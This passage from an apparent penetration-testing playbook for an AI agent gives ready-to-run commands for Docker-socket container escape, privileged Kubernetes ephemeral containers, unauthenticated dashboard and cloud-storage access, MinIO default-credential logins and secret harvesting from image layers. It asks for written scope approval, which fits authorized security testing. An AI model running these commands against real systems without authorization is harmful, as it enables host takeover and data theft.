# If SSRF/LFI/RCE reaches /var/run/docker.sock:
curl -s --unix-socket /var/run/docker.sock http://localhost/v1.41/containers/json

# Privileged container bind-mounting host root → read host filesystem (proof of escape):
```

> **⚠ Caution — resource-creating:** `containers/create` + `start` writes a new privileged container to the target host (mounts host `/`). Run ONLY with explicit written scope approval. Remove the artifact immediately after proof: `curl --unix-socket /var/run/docker.sock -X DELETE "http://localhost/v1.41/containers/poc?force=1"`.

```bash
curl -s --unix-socket /var/run/docker.sock -H 'Content-Type: application/json' \
  -X POST "http://localhost/v1.41/containers/create?name=poc" \
  -d '{"Image":"alpine","Cmd":["cat","/host/etc/hostname"],
       "HostConfig":{"Binds":["/:/host"],"Privileged":true}}'
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/v1.41/containers/poc/start
curl -s --unix-socket /var/run/docker.sock "http://localhost/v1.41/containers/poc/logs?stdout=1"
# Proof: /host/etc/hostname must differ from the container's hostname.
```

Container-escape CVEs — gate on confirmed runc version before claiming:
- **CVE-2024-21626 "Leaky Vessels" (runc ≤ 1.1.11):** `WORKDIR` pointing at a leaked `/proc/self/fd/<n>` host FD → host filesystem escape from a malicious image or `runc exec`.
- **CVE-2019-5736:** overwrite `/proc/self/exe` from inside a container → host root on next runc invocation.

**EphemeralContainers node-shell (post-token)**

> **⚠ Caution — irreversible workload mutation:** This PATCH permanently modifies a running production pod (ephemeral containers cannot be removed until pod restart) and can affect scheduling/restart behavior. Run ONLY under explicit written scope approval.

```bash
# With pods/ephemeralcontainers RBAC verb:
kubectl debug "node/$NODE" -it --image=busybox    # mounts host root at /host → chroot /host
# Or via API:
curl -sk -X PATCH "$API/api/v1/namespaces/$NS/pods/$POD/ephemeralcontainers" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/strategic-merge-patch+json' \
  -d '{"spec":{"ephemeralContainers":[{"name":"x","image":"busybox",
       "command":["sleep","1d"],"securityContext":{"privileged":true}}]}}'
```

**K8s Dashboard (port 8443) + Helm/Tiller remnants (port 44134)**

```bash
# Dashboard skip-login / token-less API (200 + real items = unauth data access):
curl -sk "https://$TARGET:8443/api/v1/secret/default"
curl -sk "https://$TARGET:8443/api/v1/namespace"

# Helm 2 Tiller remnant — gRPC on 44134, historically no auth → installs as Tiller's SA (often cluster-admin):
nmap -p 44134 -sV "$TARGET"
# helm --host $TARGET:44134 ls
```

**Bound / projected SA token — decode audience before claiming API impact**

```bash
# Modern tokens are audience-bound and rotate ~1h. Decode before asserting K8s API reuse:
echo "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool
# Check: "aud" (must match api-server audience to authenticate), "exp" (may already be expired).
# If aud is ["vault"] or a cloud service, the token will NOT authenticate to the K8s API.
```

---

### Cloud IAM (AWS / GCP / Azure)

*Supplements existing IAM enumeration and privesc sections — additional serverless, storage, and self-hosted patterns.*

**GCP Cloud Functions — unauthenticated HTTP probe**

```bash
# URL pattern: https://{REGION}-{PROJECT_ID}.cloudfunctions.net/{FUNCTION_NAME}
# Discover PROJECT_ID from JS bundles, API error bodies, or gcf-sources-* bucket names.

# Test all HTTP methods without auth (200/201/204 on DELETE/PUT/POST = critical):
```

> **⚠ Note:** POST/PUT/DELETE invoke the function's business logic and may mutate or delete data. Verify the function's documented interface before sending mutating verbs; prefer GET/OPTIONS for blind probing.

```bash
for METHOD in GET POST PUT DELETE; do
  CODE=$(curl -s -o /tmp/cf_out -w "%{http_code}" -X "$METHOD" \
    -H 'Content-Type: application/json' -d '{"test":"test"}' \
    "https://us-central1-${PROJECT_ID}.cloudfunctions.net/${FUNC}")
  echo "$METHOD -> $CODE"
  [ "$CODE" != "401" ] && [ "$CODE" != "403" ] && [ "$CODE" != "404" ] && [ "$CODE" != "405" ] \
    && echo "[!] ACCEPTED" && head -5 /tmp/cf_out
done

# Source-code bucket (gcf-sources-* pattern) — often public-readable:
curl -s "https://storage.googleapis.com/storage/v1/b?project=${PROJECT_ID}&prefix=gcf-sources" \
  -H "Authorization: Bearer $TOKEN"
# 200 with bucket items → pull source archives → inspect for embedded creds.
```

**Firebase open sign-up + Firestore public read**

```bash
# Anonymous auth enabled (any caller gets an idToken → access Firebase/Firestore):
curl -s -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=${FIREBASE_API_KEY}" \
  -H 'Content-Type: application/json' -d '{"returnSecureToken":true}'
# 200 + idToken = anonymous sign-in enabled; use token to enumerate RTDB / Firestore.

# Firestore public read (no auth needed):
curl -s "https://firestore.googleapis.com/v1/projects/${PROJECT_ID}/databases/(default)/documents"
# 200 with document data = unauthenticated read; 403 = properly restricted.
```

**GCP Artifact Registry — unauthenticated image pull**

```bash
# Pull without credentials to confirm public image registry:
crane ls "gcr.io/${PROJECT_ID}/${IMAGE}" 2>/dev/null
docker pull "gcr.io/${PROJECT_ID}/${IMAGE}" 2>/dev/null
# If successful: inspect layers for embedded secrets.
docker save "gcr.io/${PROJECT_ID}/${IMAGE}" | tar x -C /tmp/img_layers/
grep -rE 'key|secret|password|token' /tmp/img_layers/ 2>/dev/null | head -20
```

**S3 bucket upload test — common-name pattern sweep**

```bash
# The existing skill covers listing; this supplements with write-access confirmation:
for B in "${ORG}" "${ORG}-prod" "${ORG}-dev" "${ORG}-uploads" \
          "${ORG}-media" "${ORG}-backup" "${ORG}-static" "static.${ORG}.com"; do
  CODE=$(curl -sk -o /dev/null -w "%{http_code}" "https://${B}.s3.amazonaws.com/")
  [ "$CODE" != "404" ] && echo "$B -> HTTP $CODE"
done
# If bucket lists objects: confirm write access with a non-destructive PUT (new unique key, do not overwrite).
```

**MinIO — default credentials + admin API**

```bash
# Health check (no auth required on open instances):
curl -sI "http://$TARGET:9000/minio/health/live"
# Admin info endpoint:
curl -s "http://$TARGET:9000/minio/admin/v3/info"
# Web console default creds (port 9001):
curl -s -X POST "http://$TARGET:9001/api/v1/login" \
  -H 'Content-Type: application/json' \
  -d '{"accessKey":"minioadmin","secretKey":"minioadmin"}'
# S3-compatible object list:
curl -s "http://$TARGET:9000/${BUCKET}?list-type=2"
```

**Azure Blob Storage — anonymous container enumeration**

```bash
# Public-access containers (anonymous read tier):
curl -s "https://${ACCOUNT}.blob.core.windows.net/${CONTAINER}?restype=container&comp=list" | head -30
# 200 with XML blob list = anonymous read confirmed.
# Check for sensitive file patterns (.env, *.key, *.pem, backup.sql) in the listing.
```

## See also
- **docker-privesc** — after landing RCE / container exec, escalate to host or sibling containers (`rag_search "docker-privesc"`).
